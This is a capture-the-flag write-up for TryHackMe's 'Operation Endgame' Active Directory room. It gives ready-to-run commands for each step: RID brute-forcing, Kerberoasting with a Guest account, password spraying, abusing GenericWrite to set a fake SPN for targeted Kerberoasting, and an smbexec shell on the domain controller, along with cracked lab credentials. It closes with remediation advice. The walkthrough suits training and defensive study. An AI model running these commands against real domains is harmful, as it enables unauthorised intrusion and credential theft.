#  TryHackMe: Operation Endgame Write-up

![Room Banner](PoC/63c131e50a24c3005eb34678-1716506240703.png)

## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Operation Endgame
- **Difficulty:** Hard
- **Category / Domain:** Active Directory Exploitation
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `RustScan` | `Nmap` | `enum4linux-ng` | `NetExec (nxc)` | `ldapsearch` | `Impacket` | `bloodyAD` | `BloodHound` | `John the Ripper` | `Hashcat` | `xFreeRDP`
---

## 🎯 Scenario & Objective
The primary objective of this challenge is to identify misconfigurations within an **Active Directory (`thm.local`)** environment and escalate privileges step-by-step to gain full control over the **Domain Controller (`ad.thm.local`)**.

---

## 📋 Executive Summary
An internal penetration test was conducted against the `thm.local` domain to identify privilege escalation paths. Initial access was achieved via anonymous SMB/LDAP enumeration and Kerberoasting using Guest privileges, followed by password spraying and a `GenericWrite` ACL abuse (`Targeted Kerberoasting`) to compromise a privileged user. Hardcoded credentials discovered in a local PowerShell script (`C:\Scripts\syncer.ps1`) ultimately led to full **Domain Controller** compromise.



## 🛠️ Tools Used
* **Enumeration:** `RustScan`, `Nmap`, `enum4linux-ng`, `NetExec (nxc)` / `CrackMapExec`, `ldapsearch`
* **Exploitation & Dumping:** `Impacket` (`GetNPUsers.py`, `GetUserSPNs.py`, `smbexec.py`), `bloodyAD`
* **Analysis & Cracking:** `BloodHound`, `John the Ripper` / `Hashcat`
* **Access:** `xFreeRDP`

---

## 🚀 Attack Chain & Walkthrough

### 1. Initial Enumeration
First, scan the target machine using `RustScan` and `Nmap` to identify open ports and running services.
```bash
rustscan -a <TARGET_IP> -- -sC -sV -oN nmap_scan.txt
```
* **Findings:** The domain name is `thm.local`, and the Domain Controller is `ad.thm.local`.
* Using anonymous LDAP bind and SMB Guest access, enumerate and compile a list of valid domain users (`users.txt`).

```bash
nxc smb <TARGET_IP> -u 'guest' -p '' --rid-brute
```

---

### 2. Initial Access (Kerberoasting & Password Spraying)
Perform **Kerberoasting** using the Guest account to request Service Principal Name (SPN) tickets and extract hashes.
```bash
GetUserSPNs.py thm.local/guest -no-pass -dc-ip <TARGET_IP> -request -outputfile kerberoast.hashes
```
* Crack the retrieved hash using `John the Ripper` or `Hashcat` to recover the credentials for `CODY_ROY`:
  * **Username:** `CODY_ROY`
  * **Password:** `MKO)mko0`
* Perform **Password Spraying** across the enumerated user list to discover that `ZACHARY_HUNT` shares the same password.

```bash
nxc smb <TARGET_IP> -u users.txt -p 'MKO)mko0' --continue-on-success
```

---

### 3. Privilege Escalation (BloodHound & Targeted Kerberoasting)
Analyze the Active Directory attack paths using `BloodHound`, which reveals that `ZACHARY_HUNT` holds **GenericWrite** permissions over `JERRI_LANCASTER`.

1. Use `bloodyAD` to set a fake SPN on the `JERRI_LANCASTER` account:
```bash
bloodyAD --host <TARGET_IP> -d thm.local -u ZACHARY_HUNT -p 'MKO)mko0' set object JERRI_LANCASTER servicePrincipalName -v 'http/fake'
```

2. Execute **Targeted Kerberoasting** to dump and crack the account's hash:
```bash
GetUserSPNs.py thm.local/ZACHARY_HUNT:'MKO)mko0' -dc-ip <TARGET_IP> -request
```
* After cracking the hash, recover the password for `JERRI_LANCASTER`: `lovinlife!`

---

### 4. Lateral Movement & Domain Admin Access (RDP to Domain Admin)
Log into the target machine via RDP using `xFreeRDP` with `JERRI_LANCASTER`'s credentials:
```bash
xfreerdp /u:JERRI_LANCASTER /p:'lovinlife!' /v:<TARGET_IP>
```
* Inside the system, inspect `C:\Scripts\syncer.ps1` to uncover hardcoded credentials for the Domain Admin `SANFORD_DAUGHERTY` (`RESET_ASAP123`).
* Finally, use `smbexec.py` to obtain an administrative shell on the Domain Controller and retrieve the root flag:

```bash
smbexec.py thm.local/SANFORD_DAUGHERTY:'RESET_ASAP123'@<TARGET_IP>
```

---

## 📸 Proof of Concept (PoC Screenshots)
*(Place your screenshots inside a `PoC` directory in your repository and update the filenames below)*
* ![Nmap Scan](./PoC/nmap.png)
* ![BloodHound Path](./PoC/bloodhound.png)
* ![Root Flag](./PoC/flag.png)

---

## 🛡️ Remediation
* **Disable Guest & Anonymous Access:** Restrict anonymous LDAP binds and disable SMB Guest authentication across the domain.
* **Enforce Strong Password Policies:** Use complex, unique passwords for service accounts and prevent password reuse across multiple domain users.
* **Eliminate Hardcoded Credentials:** Remove plaintext passwords from scripts and configuration files, opting for secure credential managers or Managed Service Accounts (gMSA).

